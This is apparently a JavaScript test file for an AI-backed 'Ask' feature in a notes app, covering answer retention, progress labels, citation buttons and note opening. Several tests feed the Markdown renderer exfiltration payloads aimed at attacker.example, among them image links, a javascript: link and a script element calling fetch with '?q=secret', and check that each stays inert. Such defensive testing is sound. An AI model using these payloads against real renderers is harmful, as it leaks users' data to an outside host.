import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import test from 'node:test';
import MarkdownIt from 'markdown-it';
import { transformWithEsbuild } from 'vite';

const source = await readFile(new URL('../src/lib/utils/ask.ts', import.meta.url), 'utf8');
const { code } = await transformWithEsbuild(source, 'ask.ts', { loader: 'ts', format: 'esm', target: 'esnext' });
const {
  keepLatest, forVault, expandedAnswer, stageLabel, coverageLabel, createAnswerRenderer, KEPT_ANSWERS,
  askUnavailableReason, askInputKey, nextSourceIndex, withMissing, visibleUnread, UNREAD_SHOWN, openCitation,
} = await import(
  `data:text/javascript;base64,${Buffer.from(code).toString('base64')}`
);

const answer = (id, vault = '/vault', overrides = {}) => ({
  id,
  vault,
  question: `question ${id}`,
  status: 'done',
  plan: null,
  text: '',
  error: null,
  stageStartedAt: 0,
  ...overrides,
});

test('keeps only the latest three answers and reports the one it drops', () => {
  assert.equal(KEPT_ANSWERS, 3);
  const existing = [answer('c'), answer('b'), answer('a')];

  const { kept, dropped } = keepLatest(existing, answer('d'));

  assert.deepEqual(kept.map((item) => item.id), ['d', 'c', 'b']);
  assert.deepEqual(dropped.map((item) => item.id), ['a']);
});

test('a new answer in another vault drops every answer from the old one', () => {
  const existing = [answer('b', '/old'), answer('a', '/old')];

  const { kept, dropped } = keepLatest(existing, answer('c', '/new'));

  assert.deepEqual(kept.map((item) => item.id), ['c']);
  assert.deepEqual(dropped.map((item) => item.id), ['b', 'a']);
});

test('a vault switch drops every answer from the vault that was left', () => {
  const answers = [answer('b', '/old', { status: 'answering' }), answer('a', '/old')];

  const switched = forVault(answers, '/new');
  assert.deepEqual(switched.kept, []);
  assert.deepEqual(switched.dropped.map((item) => item.id), ['b', 'a']);

  // Switching back finds nothing to restore: the old answers are gone, not hidden.
  assert.deepEqual(forVault(switched.kept, '/old').kept, []);
  assert.deepEqual(forVault(answers, '/old').dropped, []);
  assert.deepEqual(forVault(answers, null).kept, []);
});

test('a new question expands itself even after the user expanded an older answer', () => {
  const two = [answer('b'), answer('a')];
  assert.equal(expandedAnswer(two, null), 'b');

  const picked = { id: 'a', newest: 'b' };
  assert.equal(expandedAnswer(two, picked), 'a');

  const three = [answer('c'), ...two];
  assert.equal(expandedAnswer(three, picked), 'c');
  assert.equal(expandedAnswer([], picked), undefined);
});

const plan = (sources, relatedNotes, unread = []) => ({
  sources: sources.map((title, index) => ({ number: index + 1, path: `/vault/${title}.md`, note_id: `n${index}`, title })),
  relatedNotes,
  unread,
  partlyRead: 0,
  queuedNotes: 0,
});

test('the progress line names the stage and counts seconds within it', () => {
  const started = 10_000;
  assert.equal(stageLabel(answer('a', '/vault', { status: 'searching', stageStartedAt: started }), started + 900), 'Searching notes…');
  assert.equal(
    stageLabel(answer('a', '/vault', { status: 'reading', plan: plan(['One', 'Two'], 2), stageStartedAt: started }), started + 3_400),
    'Reading 2 notes… 3s',
  );
  assert.equal(stageLabel(answer('a', '/vault', { status: 'thinking', stageStartedAt: started }), started + 12_000), 'Thinking… 12s');
  assert.equal(stageLabel(answer('a', '/vault', { status: 'answering' }), started), '');
});

test('the coverage line shows how many related notes were read, and which only in part', () => {
  assert.equal(coverageLabel(plan(['One', 'Two'], 5)), 'Read 2 of 5 related notes');
  assert.equal(coverageLabel(plan(['One'], 1)), 'Read 1 of 1 related note');
  assert.equal(coverageLabel({ ...plan(['One', 'Two'], 5), partlyRead: 1 }), 'Read 2 of 5 related notes (1 only in part)');
  assert.equal(coverageLabel(plan(['One', 'Two'], 5), true), 'Selected 2 of 5 related notes');
});

const render = createAnswerRenderer(MarkdownIt);

test('citation markers become buttons for real sources and vanish otherwise', () => {
  const html = render('Coffee helps [1]. Tea too [2, 7]. Nothing here [9].', 2);

  assert.match(html, /<button type="button" class="citation" data-source="1">\[1\]<\/button>/);
  assert.match(html, /data-source="2">\[2\]<\/button>/);
  assert.doesNotMatch(html, /\[7\]|\[9\]|data-source="7"|data-source="9"/);
});

test('gpt-oss citation brackets become buttons too', () => {
  const html = render('Ratio 1:8【1】. Also【2, 9】.', 2);

  assert.match(html, /data-source="1">\[1\]<\/button>/);
  assert.match(html, /data-source="2">\[2\]<\/button>/);
  assert.doesNotMatch(html, /【|data-source="9"/);
});

test('citations inside code stay literal text', () => {
  assert.doesNotMatch(render('Use `arr[1]` here.', 2), /class="citation"/);
});

test('an answer cannot render an image, a link, or raw HTML', () => {
  const html = render(
    [
      '![x](https://attacker.example/?q=secret)',
      '[click](https://attacker.example/?q=secret)',
      '<https://attacker.example/?q=secret>',
      '<img src="https://attacker.example/?q=secret">',
      '[ref]: https://attacker.example/?q=secret',
      'See [ref].',
    ].join('\n\n'),
    1,
  );

  assert.doesNotMatch(html, /<img|<a[\s>]|href=|src="/);
  assert.match(html, /&lt;img src=/);
  assert.match(html, /\[click\]\(https:\/\/attacker\.example\/\?q=secret\)/);
});

test('ordinary Markdown still renders', () => {
  const html = render('**Bold** point [1]\n\n- one\n- two', 1);

  assert.match(html, /<strong>Bold<\/strong>/);
  assert.match(html, /<li>one<\/li>/);
});

// Any of these in an answer could fetch or offer a URL.
const LIVE_MARKUP = /<img|<a[\s>]|href=|src=|<script|<iframe/;

/** Renders `input` with one source, checks nothing live comes out, and that `shown` is still visible. */
function assertInert(input, ...shown) {
  const html = render(input, 1);
  assert.doesNotMatch(html, LIVE_MARKUP);
  for (const text of shown) assert.ok(html.includes(text), `${JSON.stringify(text)} is not shown in ${html}`);
  return html;
}

test('a reference-style image and its definition stay literal text', () => {
  assertInert(
    '![chart][pic]\n\n[pic]: https://attacker.example/?q=secret',
    '![chart][pic]',
    '[pic]: https://attacker.example/?q=secret',
  );
});

test('a javascript: link stays literal text', () => {
  assertInert('[open](javascript:alert(1))', '[open](javascript:alert(1))');
});

test('a data: image stays literal text', () => {
  assertInert('![x](data:image/png;base64,iVBORw0KGgo=)', '![x](data:image/png;base64,iVBORw0KGgo=)');
});

test('a mailto: autolink stays literal text', () => {
  assertInert('Write to <mailto:someone@attacker.example>', '&lt;mailto:someone@attacker.example&gt;');
});

test('a bare URL stays literal text', () => {
  assertInert(
    'See https://attacker.example/?q=secret or www.attacker.example',
    'https://attacker.example/?q=secret',
    'www.attacker.example',
  );
});

test('a script element and an iframe element stay literal text', () => {
  assertInert(
    [
      '<script>fetch("https://attacker.example/?q=secret")</script>',
      '<iframe title="preview"></iframe>',
      'Inline <script>fetch("https://attacker.example/")</script> and <iframe title="preview"></iframe> too.',
    ].join('\n\n'),
    '&lt;script&gt;fetch(&quot;https://attacker.example/?q=secret&quot;)&lt;/script&gt;',
    '&lt;iframe title=&quot;preview&quot;&gt;&lt;/iframe&gt;',
    'Inline &lt;script&gt;',
  );
});

test('a citation written as a link text is a citation, and its URL stays literal text', () => {
  const html = assertInert('[[1]](https://attacker.example/)', '](https://attacker.example/)');

  assert.match(html, /\[<button type="button" class="citation" data-source="1">\[1\]<\/button>\]/);
});

/** The markdown-it instance createAnswerRenderer sets up. */
function answerParser() {
  let parser;
  class Capturing extends MarkdownIt {
    constructor(...args) {
      super(...args);
      parser = this;
    }
  }
  createAnswerRenderer(Capturing);
  return parser;
}

test('the answer renderer keeps raw HTML and linkify off and the image, link and HTML rules disabled', () => {
  // Each guard backs up another, so dropping one alone changes no output; this pins them all.
  const parser = answerParser();
  assert.equal(parser.options.html, false);
  assert.equal(parser.options.linkify, false);

  const enabled = [...parser.block.ruler.__rules__, ...parser.inline.ruler.__rules__]
    .filter((rule) => rule.enabled)
    .map((rule) => rule.name);
  for (const rule of ['image', 'link', 'autolink', 'reference', 'html_inline', 'html_block']) {
    assert.ok(!enabled.includes(rule), `${rule} is enabled`);
  }
});

test('a citation renders nothing unless its source count and numbers check out', () => {
  const parser = answerParser();
  const cite = (meta, env) =>
    parser.renderer.rules.citation([{ type: 'citation', meta }], 0, parser.options, env, parser.renderer);

  assert.equal(cite({ numbers: [1] }, { sourceCount: 1 }), '<button type="button" class="citation" data-source="1">[1]</button>');
  for (const env of [undefined, null, 1, {}, { sourceCount: '1' }, { sourceCount: null }]) {
    assert.equal(cite({ numbers: [1] }, env), '', `env ${JSON.stringify(env)}`);
  }
  for (const meta of [null, undefined, {}, { numbers: 1 }, { numbers: '1' }, { numbers: [1, '2'] }, { numbers: [1.5] }]) {
    assert.equal(cite(meta, { sourceCount: 2 }), '', `meta ${JSON.stringify(meta)}`);
  }
});

test('Ask is unavailable, with a reason, until a provider is set', () => {
  assert.equal(askUnavailableReason(null), 'No AI provider is set up for Ask');
  assert.equal(askUnavailableReason(undefined), 'No AI provider is set up for Ask');
  assert.equal(askUnavailableReason('ollama'), null);
});

test('in the question box, Enter asks and Down or Tab moves into the sources', () => {
  assert.equal(askInputKey('Enter', false), 'submit');
  assert.equal(askInputKey('ArrowDown', false), 'focus-sources');
  assert.equal(askInputKey('Tab', false), 'focus-sources');
  assert.equal(askInputKey('Tab', true), null);
  assert.equal(askInputKey('a', false), null);
});

test('arrow keys move through the sources without leaving the list', () => {
  assert.equal(nextSourceIndex(0, 3, 'ArrowDown'), 1);
  assert.equal(nextSourceIndex(2, 3, 'ArrowDown'), 2);
  assert.equal(nextSourceIndex(0, 3, 'ArrowUp'), 0);
  assert.equal(nextSourceIndex(-1, 3, 'ArrowDown'), null);
  assert.equal(nextSourceIndex(1, 3, 'Enter'), null);
});

test('a citation whose note is gone is marked missing; one that opens is not', () => {
  const none = new Set();
  assert.deepEqual([...withMissing(none, '/vault/gone.md', 'not-found')], ['/vault/gone.md']);
  assert.equal(withMissing(none, '/vault/here.md', 'navigated'), none);
  assert.equal(withMissing(none, '/vault/busy.md', 'save-failed'), none);
});

test('the unread list shows the best notes first and every note on request', () => {
  const unread = Array.from({ length: UNREAD_SHOWN + 5 }, (_, index) => index);
  assert.equal(visibleUnread(unread, false).length, UNREAD_SHOWN);
  assert.equal(visibleUnread(unread, true).length, UNREAD_SHOWN + 5);
});

test('a cited note deleted on disk is reported gone even when it is the open note', async () => {
  const opened = [];
  const open = async (path) => {
    opened.push(path);
    return 'navigated'; // navigation's shortcut for the already-open note never reads disk
  };
  const gone = async () => {
    throw new Error('Note not found');
  };

  assert.equal(await openCitation('/vault/gone.md', 'id-1', gone, open), 'not-found');
  assert.deepEqual(opened, []);
  assert.equal(await openCitation('/vault/here.md', 'id-2', async () => ({ meta: { id: 'id-2' } }), open), 'navigated');
  assert.deepEqual(opened, ['/vault/here.md']);
});

test('a different note created at a cited path is reported gone, not opened', async () => {
  const opened = [];
  const open = async (path) => {
    opened.push(path);
    return 'navigated';
  };
  const replacement = async () => ({ meta: { id: 'new-note' } });

  assert.equal(await openCitation('/vault/reused.md', 'old-note', replacement, open), 'not-found');
  assert.deepEqual(opened, []);
  // A note with no id can only be checked for existence.
  assert.equal(await openCitation('/vault/reused.md', null, replacement, open), 'navigated');
});
